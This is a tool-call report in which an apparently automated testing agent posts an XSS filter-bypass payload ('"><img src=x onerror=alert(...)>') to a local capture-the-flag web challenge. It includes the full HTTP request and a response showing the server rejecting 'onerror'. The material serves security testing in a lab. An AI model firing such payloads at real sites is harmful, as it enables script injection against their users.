# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: post_img_onerror_bypass
- **Call ID**: 3IcYf9lJsPmcLtCmAYGGNFic85C

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: solution="><img src=x onerror=alert(/XSS/.source)>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32776/xss25
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32776/xss25)
[info] request packet (315 bytes):
POST /xss25 HTTP/1.1
Host: 127.0.0.1:32776
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 70
Content-Type: application/x-www-form-urlencoded

solution=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28%2FXSS%2F.source%29%3E
[info] remote 127.0.0.1:32776 is open
[info] dns: 178ns, connect: 241.449µs, server: 3.935866ms, total: 4.867226ms
[info] response: HTTP/1.0 200 OK (body size: 828)
[info] response packet [size:983] saved to /home/djx/yakit-projects/temp/http-response-634958329.txt
[info] response packet (983 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 04:50:24 GMT
Content-Length: 828


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss25.css">
            <title>Dalgona - Star</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onerror'</div>
                    
                    <input type=text name=solution placeholder="Enter solution..." >>
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
